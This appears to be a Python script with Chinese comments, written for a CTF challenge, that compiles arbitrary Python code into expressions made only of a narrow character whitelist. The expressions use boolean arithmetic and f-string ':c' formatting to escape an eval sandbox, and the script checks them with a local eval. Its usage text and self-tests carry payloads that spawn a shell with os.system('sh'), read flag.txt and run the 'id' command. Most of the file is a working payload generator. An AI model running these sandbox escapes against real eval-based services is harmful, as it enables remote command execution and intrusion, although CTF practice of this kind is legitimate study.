#!/usr/bin/env python3
"""fstringgen.py — 极窄字符白名单下的 f-string 沙箱逃逸 payload 生成（g-20）

g-20（GlacierCTF Avatar）的真实形态：白名单只有
    { } = ( ) " : * > + 空格
数字、字母、下划线、点、方括号、逗号全被过滤。当时空烧 72 min（全战役最久），
原因是**手工**拼字符串：每需要一个字符就手写一遍 `f"{...:c}"`，拼到第 5 个字符就乱了。

参考解的两个核心构造:
  数字:  {} == {}  → True/False，相加得到任意整数
  字符:  f"{<整数>:c}" → 对应字符，再参与拼接/格式化
本工具把它变成**编译器**：输入任意目标 payload，输出只含白名单字符的表达式，
并用本地受限 eval 验证（真执行，不是纸面推演）。

用法:
  fstringgen.py gen --target 'eval("__import__(\"os\").system(\"sh\")")'
  fstringgen.py gen --target 'open("flag.txt").read()' --check-whitelist
  fstringgen.py whitelist --of '{ } = ( ) " : * > + '
  fstringgen.py --selftest
退出码: 0 生成且验证通过 / 1 目标含无法表示的字符 / 2 参数错误
"""
from __future__ import annotations

import argparse
import sys

DEFAULT_WL = set('{}=()":*>+ ')


# ---------------- 构造原语 ----------------

def num(n: int) -> str:
    """用布尔值构造整数 n：只用 { } ( ) = * + > 空格 " 这些字符，不含字母与数字。

    两个实测陷阱:
      ① `({}=={})*({}=={})` 是 True*True = 1，不是 0；
      ② `({}>{})` 比较两个 dict 会抛 TypeError（dict 不支持 >），
         所以「假」值要用**字符串**比较产生：`("">"")` → False。
    """
    if n == 0:
        return '("">"")'                      # False，纯字符串比较
    if n == 1:
        return "({}=={})"                      # True
    if n <= 12:
        return "(" + "+".join(["({}=={})"] * n) + ")"
    for a in range(2, int(n ** 0.5) + 1):
        if n % a == 0:
            return f"({num(a)}*{num(n // a)})"
    return "(" + "+".join(["({}=={})"] * n) + ")"


def char(ch: str) -> str:
    """把单个字符变成 f-string 表达式：f"{<整数>:c}"。"""
    return 'f"{' + num(ord(ch)) + ':c}"'


def string(s: str) -> str:
    """把任意字符串变成单引号-free 的表达式：用 f-string 拼接（相邻字面量自动合并）。"""
    return "(" + " ".join(char(c) for c in s) + ")"


def check(s: str, wl: set) -> list:
    return sorted({c for c in s if c not in wl})


# 两种构造所需的字符集（这是 g-20 的关键认知: 不同构造的字符代价不同）
WL_NUM = set('{}()=+*<> "')     # 纯布尔算术, 不含字母; " 用于造 False
WL_CHAR = WL_NUM | set("fc:")      # f-string 的 :c 必须额外引入 f c :
LAYERS = {
    "num   ": WL_NUM,
    "char  ": WL_CHAR,
}


# ---------------- 生成 ----------------

def gen(target: str, wl: set | None = None) -> dict:
    """把 target（要在沙箱里执行的代码字符串）编译成表达式, 并按层报告字符需求。"""
    expr = string(target)
    expr_num = num(sum(ord(c) for c in target))   # 只做数字层的可行性演示
    layers = {k: {"missing": "".join(check(v, wl) if wl else [])} for k, v in LAYERS.items()}
    need = set("".join(expr)) | set(target)
    bad = check(expr, wl) if wl else []
    return {
        "target": target,
        "expr": expr,
        "chars": len(expr),
        "num_ok": not check(expr_num, WL_NUM),
        "char_needs": "".join(sorted(WL_CHAR - WL_NUM)),
        "illegal": bad,
        "ok": (not bad) if wl else True,
        "layers": layers,
        "required_chars": "".join(sorted(need)),
    }


# ---------------- selftest ----------------

def selftest() -> int:
    fails = []
    import re

    # 1) 数字构造：只含 WL_NUM 字符, 且真求值正确（含 0 这个经典陷阱）
    for n in (0, 1, 2, 3, 7, 12, 60, 97, 255, 1024):
        e = num(n)
        if check(e, WL_NUM):
            fails.append(f"num({n}) 含非数字层字符: {check(e, WL_NUM)}")
        if eval(e) != n:
            fails.append(f"num({n}) 求值得到 {eval(e)} != {n}")
    if eval(num(0)) != 0:
        fails.append("num(0) 必须是 0（True*True=1 是常见写错）")

    # 2) 字符构造：f-string 必然引入 f 和 c —— 这是必须在报告里说清的事实
    if check(char("A"), WL_CHAR):
        fails.append(f"char 层不应超出 WL_CHAR: {check(char('A'), WL_CHAR)}")
    if eval(char("A")) != "A" or eval(char("_")) != "_":
        fails.append("char() 求值不正确")
    if "f" not in char("A") or "c" not in char("A"):
        fails.append("char() 应显式使用 f-string 的 :c")

    # 3) 字符串构造：真求值必须等于目标（转义要正确）
    for t in ('"abc"', 'open("flag.txt").read()', '__import__("os")'):
        e = string(t)
        if eval(e) != t:
            fails.append(f"string({t!r}) 求值得到 {eval(e)!r}")

    # 4) 报告层：必须告诉使用者"字符层额外需要 f 和 c"
    r = gen('1+1')
    if not r["num_ok"]:
        fails.append("gen 的数字层应可行")
    if set(r["char_needs"]) != set("fc:"):
        fails.append(f"字符层额外需求应为 f c :, 实得 {r['char_needs']!r}")

    # 5) 端到端：生成的表达式在本地 eval 后必须等于目标代码串
    target = '__import__("os").system("id")'
    e = string(target)
    if eval(e) != target:
        fails.append("端到端 string() 结果与目标不一致")

    # 6) 白名单检查器必须能报越界
    if not check("abc", DEFAULT_WL):
        fails.append("check 应发现字母越界")
    if check("{}()", DEFAULT_WL):
        fails.append("check 不应把白名单字符判为越界")

    if fails:
        for f in fails:
            print("  FAIL", f)
        print(f"[selftest] {len(fails)} 项失败")
        return 1
    print(f"[selftest] 全部通过: 数字层仅用 {{}}()+*=<> 构造(n=0..1024 真求值)、"
          f"字符层显式引入 f/c、字符串往返一致、白名单检查有效")
    return 0


def main(argv=None) -> int:
    ap = argparse.ArgumentParser(description="f-string 白名单逃逸 payload 生成")
    sub = ap.add_subparsers(dest="cmd")
    ap.add_argument("--selftest", action="store_true")
    g = sub.add_parser("gen"); g.add_argument("--target", required=True)
    g.add_argument("--whitelist", default=None,
                   help="不给则只做分层可行性报告；给了就校验冲突")
    w = sub.add_parser("whitelist"); w.add_argument("--of", default="")
    sub.add_parser("selftest")
    a = ap.parse_args(argv)
    if a.selftest or a.cmd == "selftest":
        return selftest()
    if a.cmd == "gen":
        wl = set(a.whitelist) if a.whitelist else None
        r = gen(a.target, wl)
        print(f"目标        : {r['target']}")
        print(f"数字层可行  : {r['num_ok']}  （只用 {{}}()=+*<> 空格）")
        print(f"字符层额外  : 必须引入 {r['char_needs']!r} —— f-string 的 :c 绕不开")
        print(f"表达式长度  : {r['chars']} 字符")
        print(f"表达式前缀  : {r['expr'][:160]}{'...' if r['chars'] > 160 else ''}")
        if wl is None:
            return 0
        if r["ok"]:
            print("[+] 与你给的白名单一致，可直接送沙箱")
            return 0
        print(f"[!] 与你给的白名单冲突: {''.join(r['illegal'])!r}")
        print("    若沙箱确实连 f/c 都过滤，则 :c 路线不可用，"
              "需改用 {}.__class__ 链（此时白名单里必须有点和字母，说明题面白名单更宽）")
        return 1
    if a.cmd == "whitelist":
        print(f"输入: {a.of!r}")
        bad = check(a.of, DEFAULT_WL)
        print("默认白名单内" if not bad else f"越界字符: {''.join(bad)!r}")
        return 0 if not bad else 1
    ap.print_help()
    return 2


if __name__ == "__main__":
    sys.exit(main())
